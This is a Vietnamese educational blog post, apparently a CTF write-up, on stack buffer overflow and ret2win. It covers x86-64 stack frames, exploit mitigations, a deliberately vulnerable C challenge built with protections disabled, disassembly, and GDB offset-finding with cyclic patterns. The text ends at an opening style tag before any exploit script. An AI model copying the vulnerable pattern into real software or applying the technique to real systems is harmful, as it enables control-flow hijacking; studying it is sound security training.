---
title: "Stack-based Buffer Overflow"
date: 2026-12-30 12:00:00 +0700
categories: [Capture Flag, Pwn]
tags: [ctf, pwn, stack, buffer-overflow, ret2win, cwe-121]
math: true
image:
  path: /assets/img/posts/stack-based-buffer-overflow.png
  alt: Stack-based Buffer Overflow
  fit: contain
---

## Định nghĩa

### Buffer và tràn buffer

- **Buffer (vùng đệm)** là một vùng nhớ liên tiếp có kích thước cố định, dùng để chứa dữ liệu như mảng `char name[64]`, chuỗi nhập từ bàn phím, mảng số, ...
- **Buffer overflow (tràn buffer)** xảy ra khi chương trình ghi nhiều byte hơn kích thước thật của buffer. Các byte dư không biến mất mà ghi tiếp sang vùng nhớ nằm cạnh buffer đó.
- **Stack-based buffer overflow** là trường hợp buffer bị tràn nằm trên **stack** — thường là biến cục bộ được khai báo trong một hàm (`char name[64];`). Vùng nhớ ngay sau buffer trên stack chứa dữ liệu điều khiển luồng của chương trình như saved RBP, stack canary, saved RIP (return address). Vì vậy ghi tràn buffer trên stack có thể dẫn tới việc đổi luồng thực thi: chương trình không quay về hàm gọi như bình thường mà nhảy tới địa chỉ do người gửi payload chọn.
- Ngược lại, **heap-based buffer overflow** là tràn buffer được cấp phát động trên heap (`malloc`, `calloc`, `new`, ...). Vùng nhớ bị ghi đè khi đó là metadata của các chunk hoặc object nằm kế bên.

Trong bài này, mục tiêu cụ thể là **ret2win**: lợi dụng tràn buffer để ghi đè saved RIP bằng địa chỉ của một hàm đã có sẵn trong binary (hàm `win`), khiến chương trình nhảy vào đó và đọc flag.

### Stack, stack frame và đỉnh stack

- **Stack (ngăn xếp)** là vùng nhớ được dành riêng cho mỗi luồng thực thi, hoạt động theo kiểu LIFO (last in, first out): dữ liệu được thêm vào và lấy ra ở cùng một đầu. Trên x86-64, stack **mọc xuống địa chỉ thấp hơn**: thêm dữ liệu thì địa chỉ giảm, lấy dữ liệu ra thì địa chỉ tăng.
- **Đỉnh stack (top of stack)** là phần tử đang nằm trên cùng của stack, tức phần tử ở **địa chỉ thấp nhất** đang được dùng. Không có thanh ghi nào tên là "top"; **thanh ghi RSP chính là thanh ghi giữ địa chỉ đỉnh stack**.
- **Stack frame (khung stack)** là phần stack được dành cho một lời gọi hàm. Khi hàm được gọi, chương trình tạo frame mới cho hàm đó; khi hàm trả về, frame bị tháo ra. Một frame thường gồm:
  - địa chỉ trả về (**return address** / saved RIP): địa chỉ instruction ngay sau lệnh `call`, để hàm biết quay về đâu khi chạy xong;
  - **saved RBP**: giá trị RBP của hàm gọi, được lưu lại để khôi phục khi hàm hiện tại kết thúc;
  - các biến cục bộ (ví dụ `char name[64]`);
  - stack canary nếu chương trình được bật bảo vệ canary.

Sơ đồ tổng quát của một stack frame trên x86-64 (địa chỉ cao ở trên, địa chỉ thấp ở dưới):

```text
        địa chỉ cao
  +------------------------------+
  | stack của hàm gọi (caller)   |
  +------------------------------+
  | return address (saved RIP)   |  <- [rbp + 8]
  +------------------------------+
  | saved RBP                    |  <- [rbp]
  +------------------------------+
  | canary (nếu có)              |  <- thường ở [rbp - 8]
  +------------------------------+
  | biến cục bộ (name[64], ...)  |  <- [rbp - X ... rbp - 1]
  +------------------------------+
        địa chỉ thấp              <- RSP (đỉnh stack)
```

Cần phân biệt hai chiều:

- Chiều stack mọc: khi gọi hàm mới, frame mới được đặt ở địa chỉ **thấp hơn** frame cũ.
- Chiều ghi dữ liệu vào buffer: `read(0, name, 256)` ghi lần lượt `name[0]`, `name[1]`, ... nên địa chỉ **tăng dần**. Nếu buffer nằm ở `rbp - 0x40`, ghi quá 64 byte sẽ đi lên phía địa chỉ cao hơn: đè saved RBP rồi tới saved RIP.

### Thanh ghi và các lệnh liên quan

**Thanh ghi (register)** là các ô lưu trữ nhỏ, tốc độ rất cao nằm ngay trong CPU. Chúng giữ địa chỉ, tham số hàm, kết quả tính toán tạm thời, ... x86-64 có 16 thanh ghi đa dụng 64-bit (RAX, RBX, RCX, RDX, RSI, RDI, RBP, RSP, R8–R15) cùng RIP và RFLAGS. Các tên như `EAX`, `EDI`, `ESI`, `EDX`, `ESP`, `EBP` là phần 32-bit thấp của thanh ghi 64-bit tương ứng.

Các thanh ghi xuất hiện trong bài:

| Thanh ghi | Tên đầy đủ | Nhiệm vụ | Ví dụ trong challenge |
| --- | --- | --- | --- |
| `RIP` | Instruction Pointer | Con trỏ lệnh: giữ địa chỉ của instruction tiếp theo CPU sẽ thực thi. Sau mỗi lệnh, RIP tự tăng lên lệnh kế; lệnh nhảy, `call`, `ret` thay đổi RIP. Ai điều khiển được RIP thì điều khiển được luồng chương trình. | `main` đang đứng ở `ret` (`0x40122e`); sau `ret`, RIP được nạp giá trị saved RIP. |
| `RSP` | Stack Pointer | Con trỏ đỉnh stack: giữ địa chỉ phần tử trên cùng (thấp nhất) của stack. `push` giảm RSP đi 8, `pop` tăng RSP thêm 8; `call`/`ret` cũng thay đổi RSP. | Sau prologue của `main`, RSP = RBP - 0x40, trỏ vào đầu buffer `name`. |
| `RBP` | Base Pointer (frame pointer) | Mốc của stack frame hiện tại. Biến cục bộ nằm ở địa chỉ thấp hơn RBP (`[rbp - offset]`); saved RBP ở `[rbp]`; return address ở `[rbp + 8]`. Nhờ RBP, code truy cập biến cục bộ bằng offset cố định dù RSP thay đổi khi gọi hàm khác. | `name` ở `[rbp - 0x40]`; saved RBP ở `[rbp]`; saved RIP ở `[rbp + 8]`. |
| `RDI` | arg 1 (Destination Index) | Tham số thứ nhất của hàm theo System V AMD64 ABI. | `read(0, name, 256)`: RDI = 0 (fd của stdin). `printf(fmt, name)`: RDI = địa chỉ chuỗi format. |
| `RSI` | arg 2 (Source Index) | Tham số thứ hai của hàm. | `read`: RSI = địa chỉ `name` (buffer nhận dữ liệu). `printf`: RSI = địa chỉ `name`. |
| `RDX` | arg 3 (Data) | Tham số thứ ba của hàm. | `read`: RDX = `0x100` = 256 (số byte tối đa được đọc). `write`: RDX = 13. |
| `RAX` | Accumulator | Giá trị trả về của hàm; cũng dùng làm thanh ghi tạm. | `read` trả số byte đã đọc vào RAX; `main` trả 0 qua EAX; trước khi gọi `printf` (hàm variadic), `eax = 0` báo không có tham số vector nào trong các thanh ghi XMM. |
| `RCX`, `R8`, `R9` | arg 4, 5, 6 | Các tham số tiếp theo của hàm; bài này không dùng tới. | — |

Một số lệnh quan trọng (chú ý `ret` là **lệnh**, không phải thanh ghi):

| Lệnh | Ý nghĩa | Thay đổi RSP/RBP/RIP |
| --- | --- | --- |
| `push src` | Giảm RSP 8 byte rồi ghi `src` vào `[RSP]`. | RSP -= 8 |
| `pop dst` | Đọc 8 byte tại `[RSP]` vào `dst`, sau đó tăng RSP 8 byte. | RSP += 8 |
| `call target` | Đẩy địa chỉ instruction ngay sau `call` (return address) lên stack rồi nhảy tới `target`. | RSP -= 8; RIP = target |
| `ret` | Pop 8 byte tại đỉnh stack (`[RSP]`) vào RIP, sau đó tăng RSP 8 byte. Đây là lệnh kết thúc hàm và quay về nơi gọi. | RIP = `[RSP]`; RSP += 8 |
| `leave` | Tương đương `mov rsp, rbp; pop rbp`: đưa RSP về đáy frame, bỏ vùng biến cục bộ, khôi phục saved RBP. | RSP = RBP; pop RBP |
| `sub rsp, imm` | Trừ RSP để cấp phát vùng nhớ cục bộ. | RSP -= imm |
| `lea rax, [rbp - 0x40]` | Load Effective Address: tính địa chỉ `rbp - 0x40` rồi cất vào RAX, không đọc nội dung bộ nhớ tại địa chỉ đó. | Không đổi RSP/RBP/RIP |

Vài điểm cần nhớ thêm:

- **Little-endian**: x86-64 lưu số nhiều byte theo thứ tự byte thấp trước. Địa chỉ `0x4011b9` khi ghi xuống bộ nhớ thành 8 byte `b9 11 40 00 00 00 00 00`. Khi ta ghi đè saved RIP bằng `p64(0x4011b9)`, byte `b9` nằm ở offset thấp nhất, rồi mới tới `11`, `40`, và các byte `00` phía sau.
- **`read@plt`, `printf@plt`, ...** là các stub trong PLT (Procedure Linkage Table) giúp gọi hàm trong thư viện động libc. Về quy ước gọi hàm, gọi `read@plt` giống hệt gọi `read`: tham số vẫn nằm ở RDI, RSI, RDX.
- **Caller-saved và callee-saved**: theo ABI, các thanh ghi `RBX`, `RBP`, `RSP`, `R12`–`R15` phải được hàm bị gọi (callee) giữ nguyên trước khi trả về; còn `RAX`, `RCX`, `RDX`, `RSI`, `RDI`, `R8`–`R11` là caller-saved, hàm được phép ghi đè. Vì vậy `main` phải `push rbp` để lưu RBP của hàm gọi và `pop rbp` để khôi phục trước khi return.

### Quy ước gọi hàm System V AMD64 ABI

Trên Linux x86-64, chương trình C tuân theo **System V AMD64 ABI**:

- 6 tham số nguyên/đầu tiên được truyền qua thanh ghi theo thứ tự `RDI`, `RSI`, `RDX`, `RCX`, `R8`, `R9`; các tham số còn lại đẩy lên stack.
- Giá trị trả về nằm ở `RAX`.
- Ngay khi vào một hàm (sau khi lệnh `call` đã đẩy return address 8 byte lên stack), ABI yêu cầu `RSP % 16 == 8`. Tương đương: ngay **trước** lệnh `call`, RSP phải chia hết cho 16. Chi tiết này quyết định vì sao exploit 64-bit đôi khi phải thêm một `ret` gadget để căn lại stack.
- Giữa các lần gọi hàm, callee phải bảo toàn `RSP`, `RBP` và các thanh ghi callee-saved. Đó là lý do mỗi frame có phần lưu **saved RBP** trên stack.

## Nguyên lí hoạt động

### Một lời gọi hàm diễn ra thế nào?

Đi theo đúng thứ tự các bước khi `main` được gọi và chạy xong. Giả sử ngay sau khi lệnh `call main` thực hiện xong, `RSP = S` (với `S % 16 == 8`) và tại `[S]` đã có return address để quay về `__libc_start_call_main`:

| Bước | Lệnh | RSP | RBP | RIP | Điều gì thay đổi trên stack |
| --- | --- | --- | --- | --- | --- |
| 1. Vào `main` | (sau `call main`) | `S` | RBP của libc | `main` | `[S]` chứa return address về libc |
| 2. Lưu RBP cũ | `push rbp` | `S - 8` | RBP của libc | `main` | `[S - 8]` = RBP cũ, tức **saved RBP** |
| 3. Chốt frame | `mov rbp, rsp` | `S - 8` | `S - 8` | `main` | RBP trỏ vào saved RBP; saved RIP nằm ở `[RBP + 8]` = `[S]` |
| 4. Cấp biến cục bộ | `sub rsp, 0x40` | `S - 72` | `S - 8` | `main` | Dành 64 byte cho `name[64]`, bắt đầu từ `RBP - 0x40` |
| 5. Gọi hàm con | `mov rdi/esi/edx, ...`; `call read@plt` | `S - 80` khi vào `read`, trở lại `S - 72` khi `read` ret | không đổi | nhảy vào `read` rồi quay lại instruction sau `call` | `call` đẩy return address vào stack; `read` ghi dữ liệu vào `[RSI]`; `ret` của `read` pop return address |
| 6. Dọn frame | `leave` | về `S` | được pop thành saved RBP | `main` | `mov rsp, rbp` bỏ vùng locals; `pop rbp` lấy saved RBP, RSP trỏ vào saved RIP |
| 7. Trả về | `ret` | `S + 8` | RBP của hàm gọi | `[S]` (return address) | Pop saved RIP vào RIP, CPU quay lại instruction sau `call main` trong libc |

Chi tiết từng bước:

1. **Trước khi gọi**: hàm gọi đặt tham số vào `RDI`, `RSI`, `RDX`, ... theo thứ tự ABI. Với `main(int argc, char **argv, char **envp)`, `argc` nằm ở `EDI`, `argv` ở `RSI`, `envp` ở `RDX`.
2. **`call`**: CPU đẩy địa chỉ instruction kế tiếp (return address) lên stack rồi đổi RIP thành địa chỉ hàm đích. Return address chính là thứ cho phép hàm quay về đúng chỗ sau khi chạy xong.
3. **Prologue**: `push rbp` lưu RBP của hàm gọi xuống stack; `mov rbp, rsp` lấy vị trí này làm mốc frame; `sub rsp, 0x40` dời đỉnh stack xuống để chừa chỗ cho biến cục bộ. Từ đây, mọi biến cục bộ của hàm được truy cập theo `[rbp - offset]` còn tham số/return address theo `[rbp + offset]`.
4. **Thân hàm**: mỗi lần gọi hàm con, ta đưa tham số vào các thanh ghi rồi `call`. Bên trong hàm con, `RSP` tạm thời thấp hơn nữa để chứa frame của nó; khi hàm con `ret`, RSP trở lại như trước và kết quả nằm ở RAX. RBP của `main` vẫn giữ nguyên nhờ ABI callee-saved.
5. **Epilogue**: `leave` đưa `RSP = RBP` (bỏ toàn bộ locals), rồi `pop rbp` lấy saved RBP khôi phục vào RBP. Lúc này `RSP` trỏ đúng vào saved RIP. Cuối cùng `ret` pop 8 byte tại `[RSP]` vào RIP, RSP cộng thêm 8, chương trình quay lại hàm gọi.

### Tràn buffer trên stack ghi đè cái gì?

Giả sử hàm có biến cục bộ `char name[64]` nằm ở `rbp - 0x40`, và chương trình gọi `read(0, name, 256)` — tức đọc tối đa 256 byte vào `name` mà không kiểm tra kích thước buffer:

- 64 byte đầu (payload offset `0..63`) lấp đầy `name[64]`.
- Byte `64..71` (offset `0x40..0x47`) đi tiếp vào **saved RBP** nằm tại `[rbp]`.
- Byte `72..79` (offset `0x48..0x4f`) đi tiếp vào **saved RIP** nằm tại `[rbp + 8]`.
- Byte `80+` tràn vào stack của hàm gọi.

Khi `main` chạy tới `leave`, lệnh này dùng **thanh ghi RBP** (không phải saved RBP) để đặt lại RSP, sau đó pop giá trị saved RBP từ stack vào RBP. Saved RBP bị ghi đè làm RBP của hàm gọi thay đổi khi quay về (thường gây crash ngầm nếu hàm gọi còn dùng RBP), nhưng bản thân nó không phải giá trị được nạp vào RIP. Thứ được nạp vào RIP là **saved RIP** ở `[rbp + 8]`, do lệnh `ret` pop ra.

Vì vậy, nếu ghi đè 8 byte saved RIP bằng một địa chỉ hợp lệ, ta điều khiển được RIP ngay lúc `main` return. Các hướng khai thác thường gặp:

- **Ret2win**: nhảy vào một hàm đã có sẵn trong binary (như `win()` đọc flag). Đây là hướng dùng trong bài này.
- **ROP (gadget chain)**: nếu không có hàm đích thuận tiện, ghép các đoạn code ngắn kết thúc bằng `ret` (gadget) để set thanh ghi rồi gọi hàm hệ thống.
- **Ret2libc**: nhảy vào hàm trong libc (ví dụ `system`) sau khi leak được địa chỉ libc.
- **Shellcode trên stack**: chỉ khả thi khi NX tắt và biết địa chỉ stack.

### Cách tính offset tới saved RIP

Nếu buffer bắt đầu ở `rbp - X` thì từ đầu buffer tới saved RBP có `X` byte, saved RIP nằm ngay sau đó 8 byte:

$$\text{offset}(\text{saved RIP}) = X + 8.$$

Ở ví dụ trên, `X = 0x40 = 64` nên offset tới saved RIP là `64 + 8 = 72` (`0x48`).

Khi bật stack canary, canary thường được đặt ở `rbp - 8` nằm giữa buffer và saved RBP; compiler cũng cấp thêm chỗ nên buffer bị dời xuống thấp hơn. Ví dụ `char name[64]` với `-fstack-protector-strong`: buffer ở `rbp - 0x48`, canary ở offset `64..71`, saved RBP ở `72..79`, saved RIP ở `80..87` — `X = 0x48 = 72`, offset saved RIP = `72 + 8 = 80`.

## Các cơ chế bảo vệ liên quan

Trước khi phân tích challenge, cần nắm các cơ chế sau vì `checksec` sẽ hiển thị chúng và mỗi cơ chế thay đổi cách khai thác.

### ASLR (Address Space Layout Randomization)

- **ASLR** là cơ chế của hệ điều hành: mỗi lần chạy chương trình, kernel random hóa **địa chỉ base** của các vùng nhớ như stack, heap, thư viện động (libc), vùng mmap, và cả vùng code nếu binary là PIE. Nhờ vậy địa chỉ cụ thể trong stack/libc thay đổi giữa các lần chạy, attacker không thể hard-code địa chỉ.
- Trên Linux, mức ASLR nằm ở `/proc/sys/kernel/randomize_va_space`: `0` tắt, `1` conservative, `2` bật đầy đủ (mặc định trên đa số bản Linux hiện nay).
- Lưu ý khi debug: GDB thường tắt ASLR cho tiến trình con để dễ tái lập; muốn debug đúng như thực tế có thể dùng `set disable-randomization off`.
- ASLR **không làm đổi offset** giữa các thành phần bên trong cùng một binary/libc; nó chỉ làm đổi địa chỉ base.

### PIE (Position Independent Executable)

- **PIE** là thuộc tính của binary: mã được biên dịch để có thể nạp ở địa chỉ base bất kỳ (thường dùng `-fPIE -pie`, nhiều distro bật mặc định). Khi PIE bật và ASLR bật, base của binary bị random hóa, nên địa chỉ hàm trong binary là `base + offset` — ví dụ `win` = `base + 0x11b9`, không còn là hằng số.
- **No PIE** (`-no-pie`): binary được nạp cố định, thường ở `0x400000`. `checksec` hiển thị `PIE: No PIE (0x400000)`, và địa chỉ `win` là cố định.
- Phân biệt rõ: **PIE là thuộc tính của file binary**, còn **ASLR là cơ chế của hệ điều hành**. Binary no-PIE vẫn chịu ASLR ở stack/libc/heap; binary PIE khi ASLR tắt (hoặc `setarch -R`) thì base vẫn có thể cố định.
- Khi PIE bật, muốn nhảy vào một hàm trong binary phải **leak** một địa chỉ code/thư viện trước (qua buffer over-read, format string, ...) để tính base. Trong bài này binary no-PIE nên không cần leak cho `win`.

### Stack canary

- **Stack canary** là một giá trị ngẫu nhiên (8 byte trên x86-64) được đặt giữa vùng biến cục bộ và saved RBP, thường ở `[rbp - 8]`. Giá trị gốc được lưu trong thread-local storage; trên glibc x86-64 thường đọc từ `fs:0x28`. Byte thấp nhất của canary thường là `0x00`.
- Ở prologue, compiler chép canary vào stack frame. Trước khi `leave` và `ret`, compiler so sánh canary trên stack với giá trị gốc ở `fs:0x28`. Nếu khác (tức buffer overflow đã ghi đè qua canary), chương trình gọi `__stack_chk_fail()` → in `*** stack smashing detected ***` và abort (SIGABRT) trước khi kịp dùng saved RIP.
- Vì canary nằm giữa buffer và saved RBP, muốn ghi tới saved RIP bắt buộc phải đi qua 8 byte canary. Các hướng vượt thường gặp: leak canary (buffer over-read, format string), brute force từng byte nếu server fork giữ nguyên canary, hoặc giữ nguyên canary nếu đã biết, hoặc dùng lỗi ghi khác để đổi GOT/`__stack_chk_fail`. Byte thấp `0x00` khiến các hàm copy chuỗi như `strcpy` dừng lại ở đó, nhưng `read` thì không.
- Challenge trong bài build bằng `-fno-stack-protector` nên không có canary.

### NX (No eXecute)

- **NX** (tên khác trên Windows là DEP) đánh dấu các vùng nhớ như stack và heap là **không có quyền thực thi**. CPU có thể đọc/ghi dữ liệu ở đó nhưng nếu RIP cố fetch instruction từ stack thì sẽ fault.
- Khi NX bật: không thể đặt shellcode trong `name` rồi nhảy vào stack; hướng đi là nhảy vào code đã có quyền thực thi (`.text` của binary hoặc libc) — ret2win, ROP, ret2libc.
- Khi NX tắt (`-z execstack`): có thể đặt shellcode sau saved RIP rồi nhảy vào buffer — khả thi nếu biết địa chỉ stack (hoặc brute force).
- Challenge trong bài có `NX enabled`, nhưng ret2win vẫn hoạt động vì `win` nằm trong vùng code thực thi của binary.

### RELRO (RELocation Read-Only)

- **RELRO** bảo vệ bảng GOT — nơi lưu địa chỉ các hàm libc sau khi dynamic linker resolve.
- **Partial RELRO**: một phần GOT vẫn ghi được (đặc biệt `.got.plt`), phù hợp với các kỹ thuật ghi đè GOT/ret2dlresolve.
- **Full RELRO**: dynamic linker resolve hết các symbol ngay khi khởi động (`BIND_NOW`) rồi đánh dấu toàn bộ GOT thành read-only.
- Challenge này chỉ ở mức Partial RELRO, nhưng hướng ret2win không cần tới GOT nên không ảnh hưởng.

### Stack alignment 16 byte

Theo ABI System V AMD64, trước mỗi lệnh `call`, RSP phải chia hết cho 16; `call` đẩy return address 8 byte nên lúc vào hàm, `RSP % 16 == 8`. Nếu ta nhảy trực tiếp vào một hàm bằng lệnh `ret` (không qua `call`), RSP có thể sai alignment; nhiều hàm libc dùng lệnh SSE (`movaps`, ...) yêu cầu địa chỉ 16-byte aligned, sai alignment sẽ gây SIGSEGV. Cách xử lý phổ biến là thêm một gadget `ret` trước đích nhảy để RSP tiêu thêm 8 byte, được trình bày cụ thể ở phần exploit.

## Phân tích challenge cụ thể

### Đề bài và cách build

Binary `chall` hỏi tên người dùng, in lại lời chào, và có sẵn hàm `win()` đọc `/flag.txt`:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void setup(void) {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
}

void win(void) {
    system("cat /flag.txt");
    exit(0);
}

int main(void) {
    char name[64];

    write(1, "Ten cua ban: ", 13);
    read(0, name, 256);
    printf("Xin chao, %s!\n", name);
    return 0;
}
```

Binary trong bài được build bằng:

```bash
gcc -O0 -fno-stack-protector -no-pie -fcf-protection=none chall.c -o chall
```

- `-O0`: giữ layout stack đơn giản, không tối ưu mất biến.
- `-fno-stack-protector`: tắt stack canary.
- `-no-pie`: tắt PIE để địa chỉ code cố định.
- `-fcf-protection=none`: bỏ chỉ thị CET (`endbr64`) cho gọn.

Kiểm tra binary bằng `checksec`:

```text
$ checksec --file=chall
[*] '/home/ctf/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Đối chiếu với các định nghĩa ở trên:

| Trường | Giá trị | Ý nghĩa trong challenge này |
| --- | --- | --- |
| Arch | `amd64-64-little` | x86-64, ô stack 8 byte, little-endian, tham số ở RDI/RSI/RDX... |
| RELRO | Partial RELRO | GOT còn ghi được một phần; hướng ret2win không cần GOT |
| Stack | No canary found | Không có canary giữa `name` và saved RBP → ghi tràn thẳng tới saved RIP được |
| NX | NX enabled | Stack không thực thi → không dùng shellcode trên stack, chuyển sang ret2win/ROP |
| PIE | No PIE (0x400000) | Địa chỉ code cố định, `win` luôn ở `0x4011b9`, không cần leak base |
| Stripped | No | Còn symbol, `win` hiện khi dùng `nm`, `objdump` hoặc `ELF` của pwntools |

Lưu ý: dù binary no-PIE, **ASLR vẫn bật** cho stack và libc; chỉ có vùng code của binary là cố định. Ret2win trong bài không cần biết địa chỉ stack/libc nên ASLR không cản trở.

### Disassembly của `main` và `win`

```text
00000000004011b9 <win>:
  4011b9: push   rbp
  4011ba: mov    rbp,rsp
  4011bd: lea    rax,[rip+0xe40]        # 402004: "cat /flag.txt"
  4011c4: mov    rdi,rax
  4011c7: call   401040 <system@plt>
  4011cc: mov    edi,0x0
  4011d1: call   401080 <exit@plt>

00000000004011d6 <main>:
  4011d6: push   rbp
  4011d7: mov    rbp,rsp
  4011da: sub    rsp,0x40
  4011de: mov    edx,0xd
  4011e3: lea    rax,[rip+0xe28]        # 402012: "Ten cua ban: "
  4011ea: mov    rsi,rax
  4011ed: mov    edi,0x1
  4011f2: call   401030 <write@plt>
  4011f7: lea    rax,[rbp-0x40]         # rax = &name[0]
  4011fb: mov    edx,0x100              # 256 byte
  401200: mov    rsi,rax                # rsi = &name[0]
  401203: mov    edi,0x0                # rdi = stdin
  401208: call   401060 <read@plt>
  40120d: lea    rax,[rbp-0x40]         # in lại name
  401211: mov    rsi,rax
  401214: lea    rax,[rip+0xe05]        # 402020: "Xin chao, %s!\n"
  40121b: mov    rdi,rax
  40121e: mov    eax,0x0
  401223: call   401050 <printf@plt>
  401228: mov    eax,0x0
  40122d: leave
  40122e: ret
```

Đọc từng đoạn và để ý vai trò từng thanh ghi:

- **Prologue `4011d6`–`4011da`**: `push rbp` lưu RBP của hàm gọi xuống stack (saved RBP); `mov rbp, rsp` chốt mốc frame; `sub rsp, 0x40` dời RSP xuống 64 byte để cấp chỗ cho `name[64]`. Vì vậy `name` bắt đầu ở `rbp - 0x40` và chiếm `rbp - 0x40` .. `rbp - 0x1`.
- **`write(1, "Ten cua ban: ", 13)` (`4011de`–`4011f2`)**: `rdx = 0xd` (13 byte), `rsi = 0x402012` (địa chỉ chuỗi), `rdi = 1` (stdout), gọi `write@plt`. Hàm `write` đọc 13 byte từ `[rsi]` và ghi ra fd `rdi`; kết quả trả về ở RAX (số byte đã ghi).
- **`read(0, name, 256)` (`4011f7`–`401208`)**:
  - `lea rax, [rbp-0x40]`: tính địa chỉ `name[0]` cất vào RAX.
  - `mov edx, 0x100`: tham số thứ 3 (RDX) = 256 byte.
  - `mov rsi, rax`: tham số thứ 2 (RSI) = `&name[0]` — buffer nhận dữ liệu.
  - `mov edi, 0x0`: tham số thứ 1 (RDI) = 0 — fd của stdin.
  - `call read@plt`: `call` đẩy return address `0x40120d` lên stack rồi nhảy vào `read`; kernel copy tối đa 256 byte từ stdin vào vùng nhớ bắt đầu tại `name[0]`. Đây chính là lỗi: `read` không biết vùng đệm thật chỉ có 64 byte.
- **`printf("Xin chao, %s!\n", name)` (`40120d`–`401223`)**: `rsi = &name[0]`, `rdi = format`, `eax = 0` vì `printf` là hàm variadic (không truyền tham số dấu phẩy động nào trong các thanh ghi vector XMM). Format là hằng số nên không có lỗi format string; `%s` đọc từ `name` cho tới khi gặp byte `0x00`. Nếu payload có byte `0x00` (như trong `p64(win)`) thì printf dừng sớm ở đó, không ảnh hưởng bước tràn.
- **Epilogue `401228`–`40122e`**: `mov eax, 0` đặt giá trị trả về; `leave` = `mov rsp, rbp; pop rbp` — đưa RSP về `rbp`, pop saved RBP vào RBP, RSP còn trỏ vào saved RIP; `ret` pop saved RIP vào RIP và RSP += 8. Nếu saved RIP bình thường, RIP quay về libc sau `call main`; nếu saved RIP bị ghi đè, RIP nhảy tới địa chỉ ta chọn.

### Stack frame của `main`

<p align="center">
  <img src="/assets/img/posts/stack-based-buffer-overflow/stack-frame.svg" alt="Stack frame của main: name[64] ở rbp-0x40, saved RBP ở rbp, saved RIP ở rbp+0x08" width="1000" height="470">
  <br>
  <em>Hình 1. Stack frame của main() khi biên dịch với các flag trên. read() ghi từ name[0] đi lên địa chỉ cao hơn, nên chỉ cần payload dài hơn 64 byte là bắt đầu đè sang saved RBP.</em>
</p>

Bảng ánh xạ offset của payload (khi không có canary):

| Offset trong payload | Vùng bị ghi | Ghi chú |
| --- | --- | --- |
| `0..63` | `name[0..63]` | Nằm trong buffer, byte 0 ghi vào `name[0]`, ... |
| `64..71` | saved RBP tại `[rbp]` | Đổi giá trị RBP sau khi `leave` pop; thường gây crash ở hàm gọi nhưng chưa trực tiếp điều khiển RIP |
| `72..79` | saved RIP tại `[rbp + 8]` | 8 byte được `ret` nạp vào RIP → kiểm soát luồng |
| `80+` | stack của hàm gọi | Tràn tiếp vào frame của libc/caller nếu payload dài hơn 80 byte |

### Xác nhận offset bằng cyclic pattern

Để chắc chắn offset saved RIP đúng là 72, gửi một chuỗi de Bruijn (`cyclic`) dài 200 byte, mỗi cửa sổ 8 byte là duy nhất:

```bash
python3 -c "from pwn import *; open('pat.bin','wb').write(cyclic(200, n=8))"
gdb -q ./chall
```

Trong GDB:

```text
pwndbg> run < pat.bin
Ten cua ban: Xin chao, aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaaaaaanaaaaaaaoaaaaaaapaaaaaaaqaaaaaaaraaaaaaasaaaaaaataaaaaaauaaaaaaavaaaaaaawaaaaaaaxaaaaaaayaaaaaaa!
Program received signal SIGSEGV, Segmentation fault.
=> 0x40122e <main+88>: ret
pwndbg> x/gx $rsp
0x7fffffffd1b8: 0x616161616161616a
pwndbg> p/x $rbp
$1 = 0x6161616161616169
```

Giải thích: saved RBP bị ghi đè thành `0x6161616161616169` (8 byte pattern tại offset 64), saved RIP ở đỉnh stack bị ghi đè thành `0x616161616161616a` (8 byte pattern tại offset 72). `ret` cố nạp giá trị này vào RIP; vì `0x616161616161616a` là địa chỉ không hợp lệ (non-canonical) nên CPU fault ngay tại lệnh `ret` và RIP trong GDB vẫn hiển thị `0x40122e`; giá trị sắp nạp nằm ở `[rsp]`. Tìm vị trí của chuỗi trong pattern:

```python
>>> cyclic_find(0x616161616161616a, n=8)
72
```

Đúng offset 72. Với kiến trúc 32-bit thì dùng `n=4` (mỗi ô stack 4 byte).

### Thử trực tiếp: payload → stack

Đoạn dưới mô phỏng frame của `main` trong bài. Nhập payload dạng hex hoặc ASCII, bấm các preset để xem từng byte ghi vào `name[64]`, saved RBP, saved RIP và kết quả khi `ret`. Bật thêm `stack canary` để thấy offset saved RIP tăng từ 72 lên 80 và cơ chế phát hiện tràn.

<div class="sbo-demo" id="sbo-demo">
  <div class="sbo-head">Payload → stack visualizer</div>
  <p class="sbo-desc">Mỗi ô trong <code>name[64]</code> hiển thị <code>offset</code> (chỉ số byte) và giá trị hex. Hàng <code>saved RBP</code> / <code>saved RIP</code> là 8 byte ngay sau buffer; chế độ hex nhận cả chuỗi hex liền nhau hoặc cách nhau bởi dấu cách.</p>
  <div class="sbo-toolbar">
    <div class="sbo-modes">
      <label><input type="radio" name="sbo-mode" value="hex" checked> Hex</label>
      <label><input type="radio" name="sbo-mode" value="ascii"> ASCII</label>
      <label class="sbo-check"><input type="checkbox" id="sbo-canary"> stack canary</label>
    </div>
    <div class="sbo-presets">
      <button type="button" class="sbo-btn" data-preset="a32">32 A</button>
      <button type="button" class="sbo-btn" data-preset="a72">72 A</button>
      <button type="button" class="sbo-btn" data-preset="a80">80 A</button>
      <button type="button" class="sbo-btn primary" data-preset="win">ret2win + ret</button>
      <button type="button" class="sbo-btn" data-preset="noret">win thiếu ret</button>
      <button type="button" class="sbo-btn" id="sbo-clear">Xóa</button>
    </div>
  </div>
  <textarea id="sbo-input" class="sbo-input" rows="2" spellcheck="false" autocomplete="off" aria-label="Payload"></textarea>
  <div class="sbo-err" id="sbo-err"></div>
  <div class="sbo-layout">
    <div class="sbo-stack">
      <div class="sbo-dir top">địa chỉ cao ↑ — stack mọc xuống</div>
      <div class="sbo-row" id="sbo-row-rip"></div>
      <div class="sbo-row" id="sbo-row-rbp"></div>
      <div class="sbo-row" id="sbo-row-canary"></div>
      <div class="sbo-buffer">
        <div class="sbo-buffer-head" id="sbo-buffer-head"></div>
        <div class="sbo-cells" id="sbo-cells"></div>
        <div class="sbo-buffer-foot"><span>offset 0</span><span>offset 63</span></div>
      </div>
      <div class="sbo-dir bottom">địa chỉ thấp ↓</div>
    </div>
    <div class="sbo-side">
      <div class="sbo-stats" id="sbo-stats"></div>
      <div class="sbo-verdict" id="sbo-verdict"></div>
    </div>
  </div>
</div>

<style>
